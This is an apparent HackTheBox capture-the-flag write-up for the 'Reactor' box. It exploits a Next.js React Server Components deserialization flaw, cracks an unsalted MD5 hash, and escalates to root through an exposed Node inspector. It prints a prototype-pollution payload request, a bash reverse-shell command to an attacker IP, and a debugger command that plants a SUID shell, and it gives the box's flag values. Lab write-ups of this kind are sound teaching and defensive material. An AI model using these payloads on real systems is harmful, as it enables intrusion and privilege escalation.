---
tags:
  - CTF
  - HackTheBox
  - writeup
  - ssti
  - rsc-deserialization
  - nextjs
  - prototype-pollution
  - hash-cracking
  - node-inspector
  - linux-privesc
difficulty: Easy
platform: HackTheBox
date: 2026-05-28
status: Pwned ✅
flags:
  user: b45dbec864d2d7936c32d0c2d8bb0a2a
  root: db8a12dccbd062a559b13c7d20cbe80b
---

# Reactor — HackTheBox

---

## Summary
Reactor is an Easy Linux box running a Next.js 15.0.3 App Router app ("ReactorWatch") on port 3000 that exposes no routes, forms, or APIs. The entry point is CVE-2025-66478 / CVE-2025-55182, an unauthenticated RCE in the React Server Components Flight deserializer reachable via the `Next-Action` header with a prototype-pollution gadget that reaches the `Function` constructor. This yields code execution as the `node` service user. A node-readable SQLite database (`/opt/reactor-app/reactor.db`) stores an unsalted MD5 hash for `engineer`, cracked to `reactor1`, giving the user flag. Root is obtained from a root-owned `uptime-monitor.service` started with `node --inspect=127.0.0.1:9229`; attaching to the debugger executes arbitrary JavaScript as root.

---

## Flags
| Flag | Value |
|---|---|
| User flag | `b45dbec864d2d7936c32d0c2d8bb0a2a` |
| Root flag | `db8a12dccbd062a559b13c7d20cbe80b` |

---

## Enumeration
```bash
# /etc/hosts
<TARGET_IP>  reactor.htb www.reactor.htb

nmap -sC -sV -p- <TARGET_IP>
# 22/tcp   OpenSSH 9.6p1 Ubuntu
# 3000/tcp Next.js (X-Powered-By: Next.js; RSC Vary headers => App Router 15.x)
```
The app on 3000 is a static SSR dashboard. Manifest, chunk, vhost, and content-discovery enumeration all return nothing: only `/` exists. The RSC headers (`Vary: RSC, Next-Router-State-Tree`, `x-nextjs-prerender`, `x-nextjs-cache`) identify Next.js 15.x App Router, which maps to the late-2025 RSC deserialization RCE.

> [!tip]
> **Empty Enumeration Is a Signal**
> When a recognized framework returns nothing to route/dir/API fuzzing, stop guessing paths and pivot to "what is the newest CVE for this exact stack/version." Framework fingerprint > wordlist.

---

## Step 1 — CVE-2025-66478: RSC Deserialization RCE (unauth, as `node`)
Detection (a 500 with an `E{"digest"...}` RSC error confirms the deserializer is reachable):
```bash
curl -s -i -X POST "http://www.reactor.htb:<PORT>/" \
  -H 'Next-Action: 409defd89dd31eeb200d9ea02b1f325d25f5f5f3f0' \
  -H 'Next-Router-State-Tree: %5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%2Ctrue%5D' \
  -F '0={"then":"$1:__proto__:constructor:constructor"}' \
  -F '1={"x":1}'
# => 500, Content-Type: text/x-component, body: 1:E{"digest":"..."}  [VULNERABLE]
```
Exploitation uses the public PoC (msanft/CVE-2025-55182), whose gadget runs `child_process.execSync` and returns stdout inside the error `digest` field:
```bash
python3 poc.py http://www.reactor.htb:<PORT>/ 'bash -c "bash -i >& /dev/tcp/<YOUR_IP>/9001 0>&1"'
# => reverse shell as uid=999(node)
```

> [!note]
> **RSC RCE Needs No Server Actions**
> CVE-2025-55182 affects any App Router app rendering Server Components, even with no explicit Server Function endpoints. The "inert" app is itself the attack surface.

---

## Step 2 — Credential Recovery via SQLite + MD5 Crack (node → engineer)
```bash
# sqlite3 binary absent; read with python3
python3 - <<'PY'
import sqlite3; c=sqlite3.connect('/opt/reactor-app/reactor.db'); c.row_factory=sqlite3.Row
for r in c.execute('SELECT * FROM users'): print(dict(r))
PY
# engineer : 39d97110eafe2a9a68639812cd271e8e  (unsalted MD5)
```
```bash
hashcat -m 0 -a 0 39d97110eafe2a9a68639812cd271e8e /usr/share/wordlists/rockyou.txt
# 39d97110eafe2a9a68639812cd271e8e:reactor1
su - engineer    # password: reactor1
cat ~/user.txt
```

> [!warning]
> **Service Accounts Read App Secrets**
> The `node` service user could read the app's own SQLite DB. Unsalted MD5 + node-readable storage = instant credential pivot.

---

## Step 3 — Node Inspector Abuse (engineer → root)
```bash
cat /etc/systemd/system/uptime-monitor.service
# User=root
# ExecStart=/usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js

curl -s http://127.0.0.1:9229/json   # grab webSocketDebuggerUrl / UUID
node inspect 127.0.0.1:9229
```
At the debug prompt, execute as root (note the `exec("...")` string form):
```
debug> exec("process.mainModule.require('child_process').execSync('cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash').toString()")
```
```bash
/tmp/rootbash -p
cat /root/root.txt
```

> [!important]
> **`--inspect` on a Root Service = Local Root**
> Any user who can reach the inspector port gets full JS execution in that process. A root-owned `--inspect` service is a direct local privesc. Common in real production Node deployments left in debug mode.

---

## Attack Chain Summary
```
Port 3000 Next.js 15 App Router (no routes)
  → CVE-2025-66478 RSC Next-Action prototype-pollution gadget
  → RCE as node (uid 999)
→ /opt/reactor-app/reactor.db (sqlite, node-readable)
  → MD5 engineer:reactor1 (rockyou)
  → su engineer → user.txt
→ uptime-monitor.service: node --inspect=127.0.0.1:9229 as root
  → attach debugger → execSync as root → SUID bash
  → /root/root.txt
```

---

## Key Concepts

**React Server Components Flight Deserialization (CVE-2025-55182 / -66478)**
The RSC "Flight" protocol deserializes attacker-controlled input from `Next-Action` multipart bodies. A "thenable" object (`{"then": "$1:__proto__:constructor:constructor"}`) walks the prototype chain to the `Function` constructor, granting arbitrary JS execution in the Node process. Affects App Router on Next.js 15.x/16.x regardless of whether the app defines Server Actions.

**Unsalted Hash Storage**
Storing passwords as bare MD5 (no salt, no work factor) means any disclosure is a near-instant crack. On a GPU, the full rockyou keyspace runs in seconds. Salting defeats precomputation; a slow KDF (argon2/bcrypt) defeats brute force.

**Node.js Inspector Protocol**
`--inspect` opens a debugger that has full access to the process's runtime. There is no authentication beyond knowing the host:port:UUID. A privileged process started with `--inspect` lets any local user who reaches the port run code at that process's privilege level.

---

## Tools Used
| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `curl` | RSC CVE detection and exploitation |
| `python3` | PoC execution, SQLite reading |
| `hashcat` | MD5 hash cracking (`-m 0`) |
| `node inspect` | Attaching to the root debugger for privesc |

---

## Lessons Learned
1. **Empty enumeration is information.** A recognized framework returning nothing to fuzzing points at a version-specific CVE, not a hidden path. Fingerprint the stack and search the freshest disclosures.
2. **Verify the CVE before committing to a payload.** Matching headers to a vuln is a hypothesis; a benign detection request (the `E{"digest"}` 500) confirms it before weaponizing.
3. **Read exploit code before running it.** The PoC's CLI and gadget (output-via-digest, not a `--cmd` flag) only became clear from the source; guessing the interface wasted a run.
4. **Debug interfaces are credentials.** `--inspect`, JDWP, and similar debuggers grant code execution at the process's privilege with no auth. Always check listening localhost debug ports during privesc.

---

*HackTheBox — Reactor | Pwned*
